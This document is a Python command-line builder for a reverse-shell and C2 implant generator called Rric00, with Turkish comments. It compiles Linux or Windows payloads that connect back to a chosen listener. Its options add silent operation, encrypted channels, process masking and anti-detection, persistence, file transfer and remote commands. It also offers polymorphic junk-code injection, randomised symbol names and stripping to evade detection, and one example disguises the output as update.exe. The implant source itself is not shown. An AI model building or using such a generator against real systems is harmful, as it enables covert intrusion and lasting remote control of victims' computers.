#!/usr/bin/env python3
"""
Rric00 Payload Builder (Generator CLI)
builder.py

Rric00 Ters Kabuk (Reverse Shell) için otomatik payload üretim aracıdır.
Projedeki orijinal C kaynak kodlarını (Single Source of Truth) doğrudan girdi
olarak kullanır; operatörün belirttiği IP/Port/OS değerlerini preprocessor
makrolarıyla (-D) enjekte ederek derleme yapar.

Kullanım:
  python3 builder.py --lhost 192.168.1.100 --lport 4444 --os linux
  python3 builder.py --no-silent --crypto --os linux
  python3 builder.py --help
"""

import argparse
import sys
import time
from pathlib import Path

# Core modül yolunu ekle
CURRENT_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(CURRENT_DIR))

from core.config_patcher import ConfigPatcher
from core.compiler import PayloadCompiler
from core.obfuscator import PayloadObfuscator

# Rich terminal kütüphanesi bileşenleri (Görsel TUI ve progress için)
from rich import box
from rich.console import Console
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TaskProgressColumn
from rich.prompt import Prompt, IntPrompt, Confirm
from rich.table import Table
from rich.text import Text


def print_rich_banner(console: Console = None):
    """
    Generator başlangıç afişini (banner) rich.Panel içinde
    çift kenarlık ve kırmızı vurgu ile stilize gösterir.
    """
    if console is None:
        console = Console()

    banner = r"""
  ____       _      ___   ___    ____                           _             
 |  _ \ _ __(_) ___/ _ \ / _ \  / ___| ___ _ __   ___ _ __ __ _| |_ ___  _ __ 
 | |_) | '__| |/ __| | | | | | | |  _ / _ \ '_ \ / _ \ '__/ _` | __/ _ \| '__|
 |  _ <| |  | | (__| |_| | |_| | |_| |  __/ | | |  __/ | | (_| | || (_) | |   
 |_| \_\_|  |_|\___|\___/ \___/ \____|\___|_| |_|\___|_|  \__,_|\__\___/|_|   
    """
    console.print(Panel(
        banner.strip("\n"),
        title="[bold red]Rric00 Generator v2.0[/]",
        subtitle="Single-Source Payload Builder",
        border_style="bright_red",
        box=box.DOUBLE_EDGE
    ))


def print_banner():
    """Standart metin formatında banner ekrana basar (CLI uyumluluk için)."""
    banner = r"""
  ____       _      ___   ___    ____                           _             
 |  _ \ _ __(_) ___/ _ \ / _ \  / ___| ___ _ __   ___ _ __ __ _| |_ ___  _ __ 
 | |_) | '__| |/ __| | | | | | | |  _ / _ \ '_ \ / _ \ '__/ _` | __/ _ \| '__|
 |  _ <| |  | | (__| |_| | |_| | |_| |  __/ | | |  __/ | | (_| | || (_) | |   
 |_| \_\_|  |_|\___|\___/ \___/ \____|\___|_| |_|\___|_|  \__,_|\__\___/|_|   
 ─────────────────────────────────────────────────────────────────────────────
 Rric00 Automated Payload Generator & Cross-Compiler v2.0 (Single-Source Core)
 ─────────────────────────────────────────────────────────────────────────────
    """
    print(banner)


def parse_arguments():
    """Komut satırı argümanlarını (CLI) ayrıştırır."""
    parser = argparse.ArgumentParser(
        description="Rric00 Payload Generator — Otomatik C2 Implant Derleyici",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Örnekler:\n"
               "  python3 builder.py --lhost 192.168.1.50 --lport 4444 --os linux\n"
               "  python3 builder.py --lhost 10.0.0.5 --lport 8080 --os windows --output output/update.exe\n"
               "  python3 builder.py --lhost 127.0.0.1 --lport 5099 --no-silent --crypto\n"
    )

    parser.add_argument(
        "--lhost",
        type=str,
        default="127.0.0.1",
        help="Sunucu dinleme IP adresi veya domain (Varsayılan: 127.0.0.1)"
    )

    parser.add_argument(
        "--lport",
        type=int,
        default=4444,
        help="Sunucu dinleme Port numarası (Varsayılan: 4444)"
    )

    parser.add_argument(
        "--os",
        dest="target_os",
        choices=["linux", "windows"],
        default="linux",
        help="Hedef işletim sistemi mimarisi (linux / windows)"
    )

    parser.add_argument(
        "--output",
        "-o",
        type=str,
        default=None,
        help="Üretilecek çalıştırılabilir dosya yolu (Varsayılan: output/rric00_payload[_win.exe])"
    )

    # Sessiz mod ve debug loglama kontrolü (birbirini dışlayan grup)
    silent_group = parser.add_mutually_exclusive_group()
    silent_group.add_argument(
        "--silent",
        dest="silent",
        action="store_true",
        default=True,
        help="İstemcide loglama ve konsol çıktılarını tamamen kapat (Sessiz mod / OPSEC - Varsayılan)"
    )
    silent_group.add_argument(
        "--no-silent",
        dest="silent",
        action="store_false",
        help="İstemcide konsol çıktılarını ve debug loglarını açık bırak"
    )

    parser.add_argument(
        "--crypto",
        action="store_true",
        default=False,
        help="AES-256 şifrelemeli iletişimi aktif et"
    )

    parser.add_argument(
        "--stealth",
        action="store_true",
        default=False,
        help="Process isim maskeleme ve anti-detection modunu aktif et"
    )

    parser.add_argument(
        "--persistence",
        action="store_true",
        default=False,
        help="Kalıcılık (persistence) özelliğini aktif et"
    )

    parser.add_argument(
        "--filetransfer",
        action="store_true",
        default=False,
        help="Dosya transferi yeteneğini aktif et"
    )

    parser.add_argument(
        "--commands",
        action="store_true",
        default=False,
        help="Gelişmiş komut setini aktif et"
    )

    parser.add_argument(
        "--heartbeat",
        type=int,
        default=None,
        help="Heartbeat periyodu (saniye, varsayılan: 30)"
    )

    parser.add_argument(
        "--reconnect",
        type=int,
        default=None,
        help="Maksimum yeniden bağlanma deneme sayısı (0 = sınırsız, varsayılan: 0)"
    )

    parser.add_argument(
        "--randomize-vars",
        action="store_true",
        default=False,
        help="Değişken ve fonksiyon sembol isimlerini rastgele karakterlerle değiştir (V2-2.5.2)"
    )

    parser.add_argument(
        "--junk-code",
        action="store_true",
        default=False,
        help="Junk code injection aktif et (Polimorfik payload üretimi - V2-2.5.3)"
    )

    parser.add_argument(
        "--junk-count",
        type=int,
        default=15,
        help="Enjekte edilecek junk kod bloğu sayısı (Varsayılan: 15)"
    )

    parser.add_argument(
        "--no-strip",
        dest="strip",
        action="store_false",
        default=True,
        help="Binary sembollerini sıyırma (varsayılan: strip aktif)"
    )

    parser.add_argument(
        "--interactive",
        "-i",
        action="store_true",
        help="İnteraktif menü modunda başlat"
    )

    return parser.parse_args()


def build_payload(args) -> bool:
    """
    Belirtilen argümanlara göre doğrudan projedeki C kodlarını derler.

    :param args: argparse parametreleri
    :return: Başarılı ise True
    """
    patcher = ConfigPatcher()
    compiler = PayloadCompiler()

    # 1. Konfigürasyon Doğrulama
    valid, msg = patcher.validate_config(args.lhost, args.lport)
    if not valid:
        print(f"[!] Hata: {msg}")
        return False

    # 2. Çıktı Dosya Adını Belirle
    if args.output:
        out_path = Path(args.output)
    else:
        ext = ".exe" if args.target_os == "windows" else ""
        out_path = CURRENT_DIR / "output" / f"rric00_{args.target_os}{ext}"

    rand_vars = getattr(args, "randomize_vars", False)
    junk_active = getattr(args, "junk_code", False)
    junk_cnt = getattr(args, "junk_count", 15)

    print(f"[*] Hedef Platform : {args.target_os.upper()}")
    print(f"[*] LHOST           : {args.lhost}")
    print(f"[*] LPORT           : {args.lport}")
    print(f"[*] Sessiz Mod      : {'Aktif (-DSILENT_MODE)' if args.silent else 'Pasif (Loglar açık)'}")
    print(f"[*] Şifreleme       : {'Aktif' if args.crypto else 'Pasif'}")
    print(f"[*] Gizlilik        : {'Aktif' if args.stealth else 'Pasif'}")
    print(f"[*] Sembol Değişimi : {'Aktif (Randomized)' if rand_vars else 'Pasif'}")
    print(f"[*] Junk Code       : {'Aktif (' + str(junk_cnt) + ' blok)' if junk_active else 'Pasif'}")
    print(f"[*] Çıktı Konumu    : {out_path}")

    # 3. Derleyici Ön İşlemci Bayraklarını (-D) Hazırla
    defines = patcher.build_compiler_defines(
        lhost=args.lhost,
        lport=args.lport,
        silent=args.silent,
        enable_crypto=args.crypto,
        enable_stealth=args.stealth,
        enable_filetransfer=args.filetransfer,
        enable_persistence=args.persistence,
        enable_commands=args.commands,
        heartbeat_interval=getattr(args, "heartbeat", None),
        max_reconnect=getattr(args, "reconnect", None),
    )

    # 4. Derleme İşlemini Çalıştır (Single Source of Truth)
    print("\n[*] Kaynak kodlar derleniyor (Single Source of Truth)...")
    success, res_msg = compiler.compile(
        target_os=args.target_os,
        output_binary=str(out_path),
        defines=defines,
        strip=args.strip,
        randomize_vars=rand_vars,
        junk_code=junk_active,
        junk_count=junk_cnt,
    )

    if success:
        print(f"[✓] {res_msg}")
        return True
    else:
        print(f"[!] Derleme Başarısız: {res_msg}")
        return False


def show_current_settings(
    console: Console = None,
    lhost: str = "127.0.0.1",
    lport: int = 4444,
    target_os: str = "linux",
    silent: bool = True,
    crypto: bool = False,
    stealth: bool = False,
    filetransfer: bool = False,
    persistence: bool = False,
    commands: bool = False,
    strip: bool = True,
    heartbeat: int = None,
    reconnect: int = None,
    randomize_vars: bool = False,
    junk_code: bool = False,
):
    """
    Mevcut yapılandırma ayarlarını ve özellik bayraklarını rich.Table ile
    renkli ve biçimlendirilmiş bir tablo halinde ekrana basar (V2-2.6.6).
    """
    if console is None:
        console = Console()

    table = Table(
        title="[bold cyan]Rric00 Payload Yapılandırması[/]",
        box=box.ROUNDED,
        border_style="cyan",
        show_header=True,
        header_style="bold magenta",
    )
    table.add_column("Parametre / Özellik", style="bold white", width=28)
    table.add_column("Durum / Değer", justify="center", width=24)

    # Durum formatlayıcı yardımcı fonksiyon
    def status_badge(val: bool) -> str:
        return "[bold green]✓ Aktif[/]" if val else "[dim red]✗ Pasif[/]"

    # Temel bağlantı parametreleri
    table.add_row("LHOST (Bağlantı Adresi)", f"[bold yellow]{lhost}[/]")
    table.add_row("LPORT (Hedef Port)", f"[bold yellow]{lport}[/]")
    table.add_row("Hedef Mimari / OS", f"[bold cyan]{target_os.upper()}[/]")
    table.add_row("─" * 28, "─" * 24)

    # Güvenlik ve gizleme bayrakları
    table.add_row("Sessiz Mod (OPSEC / SILENT)", status_badge(silent))
    table.add_row("AES-256 İletişim Şifreleme", status_badge(crypto))
    table.add_row("Anti-Detection / Process Mask", status_badge(stealth))
    table.add_row("Dosya Transfer Yeteneği", status_badge(filetransfer))
    table.add_row("Kalıcılık (Persistence)", status_badge(persistence))
    table.add_row("Gelişmiş Komut Seti", status_badge(commands))
    table.add_row("─" * 28, "─" * 24)

    # Obfuscation ve derleyici optimizasyonları
    table.add_row("Değişken Randomizasyonu", status_badge(randomize_vars))
    table.add_row("Junk Code Enjeksiyonu", status_badge(junk_code))
    table.add_row("Binary Sembol Strip", status_badge(strip))
    table.add_row("─" * 28, "─" * 24)

    # Ağ zamanlama parametreleri
    hb_str = f"{heartbeat} sn" if heartbeat else "30 sn (Varsayılan)"
    rec_str = f"{reconnect} deneme" if (reconnect and reconnect > 0) else "Sınırsız (0)"
    table.add_row("Heartbeat Aralığı", f"[cyan]{hb_str}[/]")
    table.add_row("Maksimum Yeniden Bağlanma", f"[cyan]{rec_str}[/]")

    console.print(table)


def show_build_summary(
    console: Console,
    lhost: str,
    lport: int,
    target_os: str,
    silent: bool,
    crypto: bool,
    stealth: bool,
    filetransfer: bool,
    persistence: bool,
    commands: bool,
    strip: bool,
    output: str,
    heartbeat: int = None,
    reconnect: int = None,
    randomize_vars: bool = False,
    junk_code: bool = False,
):
    """
    Derleme işlemi öncesinde operatörün onaylaması için
    tüm yapılandırmayı ve hedef çıktı yolunu özet olarak gösterir.
    """
    show_current_settings(
        console=console,
        lhost=lhost,
        lport=lport,
        target_os=target_os,
        silent=silent,
        crypto=crypto,
        stealth=stealth,
        filetransfer=filetransfer,
        persistence=persistence,
        commands=commands,
        strip=strip,
        heartbeat=heartbeat,
        reconnect=reconnect,
        randomize_vars=randomize_vars,
        junk_code=junk_code,
    )
    console.print(f"\n  [bold green]Hedef Çıktı Dosyası:[/] [bold cyan]{output}[/]")


def build_payload_interactive(console: Console, args) -> bool:
    """
    Rich kütüphanesi Progress göstergesi ile adımları görselleştiren
    ve sonucu Panel içinde raporlayan interaktif derleme pipeline'ı (V2-2.6.5).
    """
    patcher = ConfigPatcher()
    compiler = PayloadCompiler()

    out_path = Path(args.output) if getattr(args, "output", None) else (
        CURRENT_DIR / "output" / f"rric00_{args.target_os}{'.exe' if args.target_os == 'windows' else ''}"
    )

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        BarColumn(),
        TaskProgressColumn(),
        console=console,
        transient=False,
    ) as progress:
        pipeline = progress.add_task("[cyan]Derleme Pipeline", total=5)

        # Adım 1: Konfigürasyon ve parametre doğrulaması
        progress.update(pipeline, description="[cyan]1/5 Konfigürasyon doğrulanıyor...")
        valid, msg = patcher.validate_config(args.lhost, args.lport)
        if not valid:
            console.print(f"[bold red]  ✗ Doğrulama Hatası: {msg}[/]")
            return False
        time.sleep(0.2)
        progress.advance(pipeline)
        console.print("[green]  ✓ Konfigürasyon ve ağ parametreleri doğrulandı[/]")

        # Adım 2: Preprocessor ve derleyici bayraklarının oluşturulması
        progress.update(pipeline, description="[cyan]2/5 Preprocessor makro bayrakları hazırlanıyor...")
        defines = patcher.build_compiler_defines(
            lhost=args.lhost,
            lport=args.lport,
            silent=args.silent,
            enable_crypto=args.crypto,
            enable_stealth=args.stealth,
            enable_filetransfer=args.filetransfer,
            enable_persistence=args.persistence,
            enable_commands=args.commands,
            heartbeat_interval=getattr(args, "heartbeat", None),
            max_reconnect=getattr(args, "reconnect", None),
        )
        time.sleep(0.2)
        progress.advance(pipeline)
        console.print(f"[green]  ✓ {len(defines)} adet preprocessor (-D) bayrağı oluşturuldu[/]")

        # Adım 3: Kaynak kodların C derleyicisi ile derlenmesi (Asıl derleme adımı)
        progress.update(pipeline, description="[bold yellow]3/5 Orijinal C kaynak kodları derleniyor...")
        success, res_msg = compiler.compile(
            target_os=args.target_os,
            output_binary=str(out_path),
            defines=defines,
            strip=args.strip,
            randomize_vars=getattr(args, "randomize_vars", False),
            junk_code=getattr(args, "junk_code", False),
            junk_count=getattr(args, "junk_count", 15),
        )
        progress.advance(pipeline)

        if not success:
            console.print(f"[bold red]  ✗ Derleme Başarısız: {res_msg}[/]")
            return False
        console.print("[green]  ✓ C kaynak kodları başarıyla derlendi (Single Source)[/]")

        # Adım 4: Binary sembol strip denetimi
        progress.update(pipeline, description="[cyan]4/5 Binary strip ve sembol optimizasyonu kontrol ediliyor...")
        time.sleep(0.2)
        progress.advance(pipeline)
        console.print(f"[green]  ✓ Sembol Sıyırma (Strip): {'Aktif' if args.strip else 'Pasif'}[/]")

        # Adım 5: Çıktı dosya varlığı ve boyut doğrulaması
        progress.update(pipeline, description="[cyan]5/5 Çıktı dosyası ve bütünlük doğrulanıyor...")
        time.sleep(0.2)
        progress.advance(pipeline)
        file_size = out_path.stat().st_size if out_path.exists() else 0
        console.print(f"[green]  ✓ Payload hazır: {out_path} ({file_size:,} bayt)[/]")

    # Sonuç Paneli
    console.print()
    result_text = (
        f"[bold green]✓ Payload Başarıyla Üretildi![/]\n\n"
        f"  [bold white]Dosya Konumu :[/] [cyan]{out_path}[/]\n"
        f"  [bold white]Dosya Boyutu :[/] [yellow]{file_size:,} bayt[/]\n"
        f"  [bold white]Hedef Mimari :[/] [magenta]{args.target_os.upper()}[/]\n"
        f"  [bold white]Bağlantı     :[/] [green]{args.lhost}:{args.lport}[/]"
    )
    console.print(Panel(result_text, title="[bold]Derleme Sonucu[/]", border_style="green", box=box.ROUNDED))
    return True


def interactive_build(console: Console, target_os: str):
    """
    Kullanıcıdan adım adım bilgi alıp doğrulayan ve ardından derleme
    akışını başlatan interaktif üretim sihirbazı (Wizard - V2-2.6.3).
    """
    os_name = "🐧 Linux" if target_os == "linux" else "🪟 Windows"
    console.print(f"\n[bold cyan]─── {os_name} Payload Üretim Sihirbazı ───[/]\n")

    # 1. Temel Bağlantı Bilgilerini Al
    lhost = Prompt.ask(
        "[bold green]LHOST[/] (Dinleyici IP Adresi veya Alan Adı)",
        default="127.0.0.1",
    )
    lport = IntPrompt.ask(
        "[bold green]LPORT[/] (Dinleyici Port Numarası)",
        default=4444,
    )

    # 2. ConfigPatcher ile Giriş Güvenlik Doğrulaması
    patcher = ConfigPatcher()
    valid, msg = patcher.validate_config(lhost, lport)
    if not valid:
        console.print(f"\n[bold red][!] Geçersiz Konfigürasyon: {msg}[/]")
        Prompt.ask("\n[dim]Menüye dönmek için Enter tuşuna basın...[/]")
        return

    console.print("\n[bold yellow][*] Özellik Bayrakları (Feature Flags):[/]")

    # 3. Özellik Bayraklarını Kullanıcıya Sor
    silent = Confirm.ask("  [yellow]•[/] Sessiz Mod (OPSEC / Konsol çıktılarını sustur)", default=True)
    crypto = Confirm.ask("  [yellow]•[/] AES-256 İletişim Şifreleme", default=False)
    stealth = Confirm.ask("  [yellow]•[/] Anti-Detection (Process gizleme)", default=False)
    filetransfer = Confirm.ask("  [yellow]•[/] Dosya Transfer Yeteneği", default=False)
    persistence = Confirm.ask("  [yellow]•[/] Kalıcılık (Persistence)", default=False)
    commands = Confirm.ask("  [yellow]•[/] Gelişmiş Komut Seti", default=False)
    strip = Confirm.ask("  [yellow]•[/] Binary Strip (Sembolleri temizle)", default=True)
    randomize_vars = Confirm.ask("  [yellow]•[/] Değişken İsim Randomizasyonu (Obfuscation)", default=False)
    junk_code = Confirm.ask("  [yellow]•[/] Junk Code Enjeksiyonu (Polimorfik bloklar)", default=False)

    junk_count = 15
    if junk_code:
        junk_count = IntPrompt.ask("    [dim]Enjekte edilecek junk blok sayısı[/]", default=15)

    # 4. Çıktı Dosya Yolunu Belirle
    ext = ".exe" if target_os == "windows" else ""
    default_output = str(CURRENT_DIR / "output" / f"rric00_{target_os}{ext}")
    output = Prompt.ask("\n[bold green]Çıktı Dosya Yolu[/]", default=default_output)

    # 5. Onay Tablosunu Göster (V2-2.6.6 Entegrasyonu)
    console.print("\n[bold cyan]Yapılandırma Özeti:[/]")
    show_build_summary(
        console=console,
        lhost=lhost,
        lport=lport,
        target_os=target_os,
        silent=silent,
        crypto=crypto,
        stealth=stealth,
        filetransfer=filetransfer,
        persistence=persistence,
        commands=commands,
        strip=strip,
        output=output,
        randomize_vars=randomize_vars,
        junk_code=junk_code,
    )

    # 6. Operatörden Son Onay Al
    proceed = Confirm.ask("\n[bold]Bu ayarlarla derleme başlatılsın mı?[/]", default=True)
    if not proceed:
        console.print("[yellow][*] Derleme kullanıcı tarafından iptal edildi.[/]")
        Prompt.ask("\n[dim]Menüye dönmek için Enter tuşuna basın...[/]")
        return

    # 7. Argüman Nesnesi Oluştur ve Derlemeyi Başlat
    build_args = argparse.Namespace(
        lhost=lhost,
        lport=lport,
        target_os=target_os,
        output=output,
        silent=silent,
        crypto=crypto,
        stealth=stealth,
        filetransfer=filetransfer,
        persistence=persistence,
        commands=commands,
        strip=strip,
        heartbeat=None,
        reconnect=None,
        randomize_vars=randomize_vars,
        junk_code=junk_code,
        junk_count=junk_count,
    )

    console.print()
    build_payload_interactive(console, build_args)
    Prompt.ask("\n[dim]Ana menüye dönmek için Enter tuşuna basın...[/]")


def interactive_menu():
    """
    Rich kütüphanesi tabanlı interaktif TUI ana menü döngüsü (V2-2.6.2).
    Kullanıcıya görsel seçenekler sunar ve seçimlere göre ilgili derleme veya
    bilgi akışını tetikler. '4' seçilene kadar döngü devam eder.
    """
    console = Console()

    while True:
        # Ekranı temizle ve şık banner'ı bas
        console.clear()
        print_rich_banner(console)

        # Menü seçeneklerini renkli ve açıklamalı olarak oluştur
        menu_text = Text()
        menu_text.append("  [1] ", style="bold cyan")
        menu_text.append("🐧 Linux Payload Üret (ELF)\n")
        menu_text.append("  [2] ", style="bold cyan")
        menu_text.append("🪟 Windows Payload Üret (EXE)\n")
        menu_text.append("  [3] ", style="bold cyan")
        menu_text.append("📋 Mevcut Ayarları Göster\n")
        menu_text.append("  [4] ", style="bold cyan")
        menu_text.append("❌ Çıkış\n")

        console.print(Panel(menu_text, title="[bold green]Ana Menü[/]", border_style="green"))

        # Kullanıcıdan 1-4 arasında seçim al (varsayılan: 1)
        choice = Prompt.ask(
            "[bold green]Seçiminiz[/]",
            choices=["1", "2", "3", "4"],
            default="1"
        )

        if choice == "1":
            interactive_build(console, target_os="linux")
        elif choice == "2":
            interactive_build(console, target_os="windows")
        elif choice == "3":
            show_current_settings(console)
            Prompt.ask("\n[dim]Ana menüye dönmek için Enter tuşuna basın...[/]")
        elif choice == "4":
            console.print("\n[bold red][*] Rric00 Generator'dan çıkılıyor. İyi çalışmalar![/]")
            break


def main():
    """Ana program giriş noktası."""
    args = parse_arguments()

    if args.interactive:
        interactive_menu()
    else:
        print_banner()
        success = build_payload(args)
        if not success:
            sys.exit(1)


if __name__ == "__main__":
    main()
